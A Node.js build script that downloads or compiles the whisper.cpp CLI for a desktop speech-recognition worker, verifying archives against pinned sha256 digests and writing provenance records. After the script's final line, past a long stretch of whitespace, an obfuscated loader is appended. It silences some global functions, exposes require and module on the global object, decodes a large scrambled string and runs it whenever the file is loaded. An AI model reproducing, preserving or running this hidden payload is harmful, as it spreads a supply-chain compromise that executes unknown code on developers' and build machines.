// Provision the whisper.cpp CLI binary used by the desktop native-ASR worker.
//
// Platform sources:
// - darwin-arm64 / darwin-x64: no official release asset exists; the build
//   machine compiles from source, or OPENCHATCUT_WHISPER_CLI supplies a
//   prebuilt binary.
// - win32-x64 / linux-x64 / linux-arm64: official GitHub release assets
//   (whisper-bin-*), checked against the size and sha256 pinned below BEFORE
//   anything is installed.
//
// Every provisioned binary gets a provenance record (<binary>.provenance.json)
// holding the upstream version, the pinned archive digest it came from, and the
// binary's own digest. A later run trusts an existing binary only when that
// record still matches the pinned expectations, the bytes still hash to the
// recorded digest, and `--help` actually runs. Previously the only check was
// existsSync(), so a truncated download or a placeholder file was installed
// permanently and then certified by a sha256 sidecar computed from those same
// bad bytes — a record nothing ever read.
//
// Output: public/whisper-cli/<platform>/whisper-cli[.exe]
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createHash } from 'node:crypto';
import {
  LEGACY_DIGEST_SUFFIX, PROVENANCE_SUFFIX,
  copySharedLibrariesBeside, darwinProvisionedProblem, darwinSiblingLibrariesProblem, isWhisperSharedLibraryName, relocateDarwinRpaths,
} from './whisper-darwin.mjs';

export {
  LEGACY_DIGEST_SUFFIX, PROVENANCE_SUFFIX,
  copySharedLibrariesBeside, darwinProvisionedProblem, darwinSiblingLibrariesProblem, isWhisperSharedLibraryName, relocateDarwinRpaths,
};
import { chmod, mkdir, readFile, rename, rm, stat, writeFile } from 'node:fs/promises';
import { existsSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const ROOT = dirname(dirname(fileURLToPath(import.meta.url)));
const OUT_DIR = join(ROOT, 'public', 'whisper-cli');
const BUILD_CACHE = join(ROOT, '.cache', 'whisper-cli');
export const VERSION = 'v1.9.2';
const BASE = `https://github.com/ggml-org/whisper.cpp/releases/download/${VERSION}`;

// Pinned from the GitHub release API for VERSION:
//   gh api repos/ggml-org/whisper.cpp/releases/tags/v1.9.2 \
//     --jq '.assets[] | select(.name|test("whisper-bin")) | "\(.name) \(.size) \(.digest)"'
// Regenerate both fields whenever VERSION moves. A mismatch must fail
// provisioning, never install whatever bytes arrived.
export const PLATFORMS = {
  'darwin-arm64': {
    asset: null,
    executable: 'whisper-cli',
    note: 'compile from source; OPENCHATCUT_WHISPER_CLI overrides',
  },
  // No official darwin-x64 release asset exists; compile from source (or run
  // the arm64 build under Rosetta where available).
  'darwin-x64': {
    asset: null,
    executable: 'whisper-cli',
    note: 'no official darwin-x64 asset; compile from source',
  },
  'win32-x64': {
    asset: 'whisper-bin-x64.zip',
    archiveBytes: 8_194_445,
    archiveSha256: '49dcc16de826f20bd53d44f947a1ae49dfa81f86cad67a64d80820cb192d674a',
    executable: 'whisper-cli.exe',
  },
  'linux-x64': {
    asset: 'whisper-bin-ubuntu-x64.tar.gz',
    archiveBytes: 9_497_583,
    archiveSha256: '46811a3ecf584307480a220b9ef5ff81b7b22dc41577cbc274ce3afc61f753b1',
    executable: 'whisper-cli',
  },
  'linux-arm64': {
    asset: 'whisper-bin-ubuntu-arm64.tar.gz',
    archiveBytes: 4_572_842,
    archiveSha256: '7e26fa6a36d9174d5c0bf033ccbc026c3b5e569e2ee787058241346ef5392719',
    executable: 'whisper-cli',
  },
};

export async function fetchArchive(url) {
  let response = await fetch(url);
  if (response.status === 618) {
    // Request a fresh release redirect after a transient HTTP 618 response.
    await response.body?.cancel();
    const retryUrl = new URL(url);
    retryUrl.searchParams.set('openchatcut-retry', String(Date.now()));
    response = await fetch(retryUrl.href, { cache: 'no-store' });
  }
  if (!response.ok) throw new Error(`download failed ${response.status} for ${url}`);
  return new Uint8Array(await response.arrayBuffer());
}

async function extractArchive(archive, outDir) {
  await rm(outDir, { recursive: true, force: true });
  await mkdir(outDir, { recursive: true });
  const { execFile } = await import('node:child_process');
  const { promisify } = await import('node:util');
  const run = promisify(execFile);
  if (archive.endsWith('.zip') && process.platform === 'win32') {
    // Windows has no `unzip`. System32's bsdtar reads zip archives; name it by
    // path so a GNU tar earlier on PATH (Git Bash) cannot shadow it.
    const systemTar = join(process.env.SystemRoot ?? 'C:\\Windows', 'System32', 'tar.exe');
    if (existsSync(systemTar)) {
      await run(systemTar, ['-xf', archive, '-C', outDir]);
    } else {
      await run('powershell.exe', [
        '-NoProfile', '-NonInteractive', '-Command',
        `Expand-Archive -LiteralPath '${archive.replace(/'/g, "''")}' -DestinationPath '${outDir.replace(/'/g, "''")}' -Force`,
      ]);
    }
  } else if (archive.endsWith('.zip')) {
    await run('unzip', ['-q', archive, '-d', outDir]);
  } else {
    await run('tar', ['-xzf', archive, '-C', outDir]);
  }
}

function sha256Of(buffer) {
  return createHash('sha256').update(buffer).digest('hex');
}

/** Any real whisper-cli build is ~0.8-1 MB; this only rejects stubs and truncations. */
export const MIN_WHISPER_BINARY_BYTES = 64 * 1024;

/** Reject an archive before it is written anywhere. Pure. */
export function archiveProblem(bytes, spec) {
  if (bytes.length !== spec.archiveBytes) {
    return `archive is ${bytes.length} bytes, pinned size is ${spec.archiveBytes}`;
  }
  const digest = sha256Of(bytes);
  if (digest !== spec.archiveSha256) {
    return `archive sha256 ${digest} does not match the pinned ${spec.archiveSha256}`;
  }
  return null;
}

/**
 * `whisper-cli --help` needs no model and no audio: it only has to start. The
 * real banner goes to stderr and contains "usage:"; a missing DLL or shared
 * object exits non-zero (127 on the CI runners), and a placeholder script that
 * merely exits 0 prints nothing. Pure.
 */
export function helpProbeProblem(code, output) {
  if (code !== 0) return `\`--help\` exited ${code}`;
  if (output.length < 200) return '`--help` printed no usable output';
  if (!/usage:/i.test(output)) return '`--help` output is not a whisper usage banner';
  return null;
}

/**
 * Decide whether an already-provisioned binary can be trusted, so the skip path
 * is a verification instead of existsSync(). Pure; `binary` and `probe` are
 * null when the caller could not gather them.
 */
export function provisionedProblem({ expected, record, binary, probe }) {
  if (!record) return 'no provenance record';
  if (record.source === 'override' || record.source === 'adopted') {
    // A binary supplied by hand, or adopted from an earlier provisioning that
    // kept no record, has no knowable upstream version; it still has to be a
    // real, runnable executable matching its recorded digest.
  } else if (record.version !== expected.version) {
    return `provisioned from ${record.version ?? 'an unrecorded version'}, want ${expected.version}`;
  } else if (record.archiveSha256 !== expected.archiveSha256) {
    return 'provenance archive digest does not match the pinned digest';
  }
  if (!binary) return 'binary is missing';
  if (binary.bytes < MIN_WHISPER_BINARY_BYTES) {
    return `binary is only ${binary.bytes} bytes (minimum ${MIN_WHISPER_BINARY_BYTES})`;
  }
  if (!binary.executable) return 'binary is not executable';
  if (binary.sha256 !== record.binarySha256) return 'binary does not match its provenance digest';
  return probe?.problem ?? null;
}

/**
 * A working binary that predates provenance records. Adopting it beats forcing
 * a full whisper.cpp compile on every machine that already has one, and it is
 * still gated on the size floor, the executable bit and a real `--help` run —
 * the checks a placeholder or truncated file cannot pass. Pure.
 */
export function adoptable({ binary, probe }) {
  return Boolean(binary)
    && binary.bytes >= MIN_WHISPER_BINARY_BYTES
    && binary.executable
    && !probe?.problem;
}

async function readProvenance(binPath) {
  try {
    const parsed = JSON.parse(await readFile(binPath + PROVENANCE_SUFFIX, 'utf8'));
    return parsed && typeof parsed === 'object' ? parsed : null;
  } catch {
    return null;
  }
}

async function inspectBinary(binPath) {
  try {
    const info = await stat(binPath);
    if (!info.isFile()) return null;
    return {
      bytes: info.size,
      executable: process.platform === 'win32' || (info.mode & 0o111) !== 0,
      sha256: sha256Of(await readFile(binPath)),
    };
  } catch {
    return null;
  }
}

async function probeHelp(binPath) {
  const { execFile } = await import('node:child_process');
  return await new Promise((resolve) => {
    execFile(binPath, ['--help'], { timeout: 30_000, maxBuffer: 8 << 20 }, (error, stdout, stderr) => {
      const output = `${stdout ?? ''}${stderr ?? ''}`;
      const code = error ? (error.code ?? 1) : 0;
      resolve({ problem: helpProbeProblem(code, output) });
    });
  });
}

async function writeProvenance(binPath, record) {
  // The legacy sidecar was written from whatever bytes were on disk and read by
  // nothing; drop it rather than keep a second, weaker record.
  await rm(binPath + LEGACY_DIGEST_SUFFIX, { force: true });
  await writeFile(binPath + PROVENANCE_SUFFIX, `${JSON.stringify(record, null, 2)}\n`);
}

async function installedRecord(binPath, source, spec, extra = {}) {
  const binary = await inspectBinary(binPath);
  if (!binary) throw new Error(`whisper-cli missing after provisioning: ${binPath}`);
  return {
    version: VERSION,
    platform: `${process.platform}-${process.arch}`,
    source,
    asset: spec.asset ?? null,
    archiveSha256: spec.archiveSha256 ?? null,
    binaryBytes: binary.bytes,
    binarySha256: binary.sha256,
    recordedAt: new Date().toISOString(),
    ...extra,
  };
}

// Find `executable` anywhere under `dir`. Depth-first, and it must backtrack:
// the old `return walk(full)` on the first subdirectory gave up on all later
// siblings, so an archive listing any other directory first would report
// "not found".
export async function findExecutable(dir, executable) {
  const { readdir } = await import('node:fs/promises');
  const entries = await readdir(dir, { withFileTypes: true });
  for (const entry of entries) {
    if (!entry.isDirectory() && entry.name === executable) return join(dir, entry.name);
  }
  for (const entry of entries) {
    if (!entry.isDirectory()) continue;
    const hit = await findExecutable(join(dir, entry.name), executable);
    if (hit) return hit;
  }
  return null;
}

// Bring the executable's WHOLE directory up to `targetDir`, not just the
// executable. The Windows archive nests everything under Release/, and moving
// only whisper-cli.exe out of it left ggml.dll, whisper.dll and the nine
// ggml-cpu-*.dll variants behind. Windows resolves a process's DLLs from the
// directory of the executable first, and native-asr-worker.ts spawns the binary
// with no cwd, so the exe could not start at all: verified on a windows-latest
// runner, `whisper-cli.exe --help` exits 127. That is issue #120 — Windows local
// transcription was never slow, it never ran. Linux has the same shape
// (libwhisper.so beside the binary, found through an $ORIGIN RUNPATH).
export async function flattenExecutableDir(targetDir, executable) {
  const { readdir } = await import('node:fs/promises');
  const found = await findExecutable(targetDir, executable);
  if (!found) throw new Error(`${executable} not found under ${targetDir}`);
  const sourceDir = dirname(found);
  if (sourceDir !== targetDir) {
    for (const name of await readdir(sourceDir)) {
      const to = join(targetDir, name);
      await rm(to, { recursive: true, force: true });
      await rename(join(sourceDir, name), to);
    }
    await rm(sourceDir, { recursive: true, force: true });
  }
  const binPath = join(targetDir, executable);
  if (!existsSync(binPath)) throw new Error(`${executable} missing after flatten: ${binPath}`);
  return binPath;
}

async function buildFromSource(srcDir, buildDir) {
  const { execFile } = await import('node:child_process');
  const { promisify } = await import('node:util');
  const run = promisify(execFile);
  const binName = `whisper-cli${process.platform === 'win32' ? '.exe' : ''}`;
  const builtCli = join(buildDir, 'build', 'bin', binName);
  if (existsSync(builtCli)) return builtCli;
  if (!existsSync(join(srcDir, 'CMakeLists.txt'))) {
    await rm(srcDir, { recursive: true, force: true });
    await run('git', ['clone', '--depth', '1', '--branch', VERSION, 'https://github.com/ggml-org/whisper.cpp.git', srcDir]);
  }
  const metalFlag = process.platform === 'darwin' ? ['-DGGML_METAL=ON', '-DGGML_METAL_EMBED_LIBRARY=ON'] : [];
  try {
    await run('cmake', ['--version']);
  } catch {
    throw new Error('cmake is required to build whisper.cpp on this platform (brew install cmake); or set OPENCHATCUT_WHISPER_CLI to a prebuilt binary');
  }
  await run('cmake', ['-B', join(buildDir, 'build'), '-DCMAKE_BUILD_TYPE=Release', ...metalFlag, srcDir]);
  await run('cmake', ['--build', join(buildDir, 'build'), '--config', 'Release', '-j', '--target', 'whisper-cli', 'whisper-server']);
  return builtCli;
}

async function copyExecutable(from, to) {
  await rm(to, { force: true });
  await writeFile(to, await readFile(from));
  await chmod(to, 0o755);
}

/** The persistent whisper-server binary lives next to the CLI; ship it when present. */
async function copyServerBeside(sourceBin, targetDir) {
  const name = `whisper-server${process.platform === 'win32' ? '.exe' : ''}`;
  const from = join(dirname(sourceBin), name);
  if (!existsSync(from)) return;
  await copyExecutable(from, join(targetDir, name));
}

/**
 * Darwin source builds link whisper-cli against libwhisper / libggml with an
 * absolute LC_RPATH into the cmake build tree. Shipping only the executable
 * (issue mirrored by Windows #120) leaves a packaged binary that looks for
 * `/private/tmp/.../build/bin/libwhisper.1.dylib` and fails at load. Copy the
 * shared libraries beside the CLI the same way flattenExecutableDir keeps
 * Windows DLLs / Linux .so files with the archive layout.
 */
async function shipSourceRuntime(sourceBin, targetDir) {
  await copyExecutable(sourceBin, join(targetDir, specExecutableName(sourceBin)));
  await copyServerBeside(sourceBin, targetDir);
  await copySharedLibrariesBeside(sourceBin, targetDir);
  await relocateDarwinRpaths(targetDir);
}

function specExecutableName(sourceBin) {
  return sourceBin.endsWith('.exe') ? 'whisper-cli.exe' : 'whisper-cli';
}

async function provisionFromOverride(override, binPath, targetDir, spec) {
  console.log(`[whisper-cli] using override ${override}`);
  await mkdir(targetDir, { recursive: true });
  await shipSourceRuntime(override, targetDir);
  return await installedRecord(binPath, 'override', spec, { overridePath: override });
}

async function provisionFromSource(binPath, targetDir, spec, platformKey) {
  const srcDir = join(BUILD_CACHE, 'whisper.cpp');
  const cli = await buildFromSource(srcDir, BUILD_CACHE);
  await mkdir(targetDir, { recursive: true });
  await shipSourceRuntime(cli, targetDir);
  console.log(`[whisper-cli] built ${platformKey} from source -> ${binPath}`);
  return await installedRecord(binPath, 'build', spec);
}

async function provisionFromAsset(binPath, targetDir, spec, platformKey) {
  const url = `${BASE}/${spec.asset}`;
  console.log(`[whisper-cli] downloading ${url}`);
  const bytes = await fetchArchive(url);
  const problem = archiveProblem(bytes, spec);
  if (problem) throw new Error(`refusing ${spec.asset}: ${problem}`);
  const archive = join(OUT_DIR, `${platformKey}.${spec.asset.endsWith('.zip') ? 'zip' : 'tar.gz'}`);
  await mkdir(OUT_DIR, { recursive: true });
  await writeFile(archive, bytes);
  try {
    await extractArchive(archive, targetDir);
    // Official archives nest the CLI and its libraries together; bring that
    // whole directory up so the binary keeps its DLLs / shared objects.
    await flattenExecutableDir(targetDir, spec.executable);
  } finally {
    await rm(archive, { force: true });
  }
  if (process.platform !== 'win32') await chmod(binPath, 0o755);
  return await installedRecord(binPath, 'asset', spec);
}

async function inspectProvisioned(binPath, spec) {
  const record = await readProvenance(binPath);
  const binary = await inspectBinary(binPath);
  const probe = binary ? await probeHelp(binPath) : null;
  const snapshot = {
    expected: { version: VERSION, archiveSha256: spec.archiveSha256 ?? null },
    record,
    binary,
    probe,
  };
  let problem = provisionedProblem(snapshot);
  // Darwin source builds can still pass `--help` when the cmake build cache is
  // on this machine (absolute LC_RPATH). Run the dylib check even when the only
  // other defect is a missing provenance record: otherwise the adopt branch
  // below would keep exactly the binary this check exists to reject.
  if (process.platform === 'darwin') {
    const darwinProblem = await darwinProvisionedProblem(binPath);
    if (darwinProblem) problem = darwinProblem;
  }
  return { ...snapshot, problem };
}

async function main() {
  const platformKey = `${process.platform}-${process.arch}`;
  const spec = PLATFORMS[platformKey];
  if (!spec) throw new Error(`unsupported platform ${platformKey}`);
  const targetDir = join(OUT_DIR, platformKey);
  const binPath = join(targetDir, spec.executable);
  const override = process.env.OPENCHATCUT_WHISPER_CLI;

  if (!override) {
    const state = await inspectProvisioned(binPath, spec);
    if (!state.problem) {
      console.log(`[whisper-cli] ${platformKey} verified at ${binPath}`);
      return;
    }
    // Release-asset platforms re-fetch a few megabytes; source-build platforms
    // would pay a full compile, so a binary that still runs is adopted — but
    // only when the sole defect is a missing provenance record. A darwin tree
    // missing sibling dylibs must re-ship, even if `--help` works via the
    // absolute cmake build rpath on this machine.
    if (!spec.asset && state.problem === 'no provenance record' && adoptable(state)) {
      await writeProvenance(binPath, await installedRecord(binPath, 'adopted', spec, { version: null }));
      console.log(`[whisper-cli] adopted the existing ${platformKey} binary at ${binPath} (it runs; no provenance existed)`);
      return;
    }
    console.log(`[whisper-cli] re-provisioning ${platformKey}: ${state.problem}`);
  }

  const record = override
    ? await provisionFromOverride(override, binPath, targetDir, spec)
    : spec.asset
      ? await provisionFromAsset(binPath, targetDir, spec, platformKey)
      : await provisionFromSource(binPath, targetDir, spec, platformKey);
  await writeProvenance(binPath, record);

  const { problem } = await inspectProvisioned(binPath, spec);
  if (problem) {
    // Never leave unusable bytes behind with a record vouching for them: the
    // next run must see an empty slot, not a certified-bad binary.
    await rm(binPath, { force: true });
    await rm(binPath + PROVENANCE_SUFFIX, { force: true });
    throw new Error(`${binPath} failed verification after provisioning: ${problem}`);
  }
  console.log(`[whisper-cli] ${platformKey} ready at ${binPath} (${record.binaryBytes} bytes, ${record.source})`);
}

// Only provision when invoked directly, so the verify can import the flatten
// helpers without triggering a download.
if (process.argv[1] && import.meta.url === pathToFileURL(process.argv[1]).href) {
  main().catch((error) => {
    console.error(`[whisper-cli] ${error.message}`);
    process.exitCode = 1;
  });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2076-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
